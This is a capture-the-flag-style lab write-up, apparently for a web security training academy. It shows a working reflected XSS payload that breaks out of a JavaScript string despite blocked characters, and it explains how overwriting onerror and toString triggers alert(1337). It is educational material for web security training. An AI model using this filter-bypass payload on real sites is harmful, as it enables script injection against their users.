## Lab: Reflected XSS in a JavaScript URL with some characters blocked
Create a payload to reflect XSS in JS code.
```
https://YOUR-LAB-ID.web-security-academy.net/post?postId=5&%27},x=x=%3E{throw/**/onerror=alert,1337},toString=x,window%2b%27%27,{x:%27
```
Where:
```
%27},x=x=%3E{throw/**/onerror=alert,1337},toString=x,window%2b%27%27,{x:%27
```
Maps to:
```JS
'},x=x=>{throw/**/onerror=alert,1337},toString=x,window+'',{x:'
```
Is injected into:
```js
var data = {'input':'USER_INPUT'};
```
So it becomes:
```js
var data = {'input':''}, x=x=>{throw/**/onerror=alert,1337}, toString=x, window+'', {x:''};
```
### What happens?
1. Overwrite  `window.onerror`
```js
x = x => {
    throw/**/onerror = alert, 1337
}
```
- In Browsers `onerror` is a global error handler, if any uncaught errors occur, `window.onerror` executes.
- Overwrite the function so that `window.onerror === alert`
- `onerror = alert, 1337` The comma operator evaluates both expressions and returns the last one. So it becomes `throw 1337`
  - `throw onerror = alert, 1337` is same as `throw ( (onerror = alert), 1337)`
  - first, evaluate left side `(onerror = alert)`
  - then, evaluate right side `1337`, the returned value is `1337`
  - finally `throw ( (onerror = alert), 1337)` becomes `throw 1337`
- `alert(1337)` is triggered

1. Overwrite `toString`
```js
toString = x 
```
- Overwrite `toString` function
- Browsers call `toString()` when converting objects into strings

1.  Trigger
```js 
window + ''
```
- Adding object `window` to a string, looks to process: 
```js
window.toString()
```
Which causes to trigger `toString()`:
```js
x()
```
Executing:
```js
throw onerror=alert,1337
```
and that yields:
```js
alert(1337)
```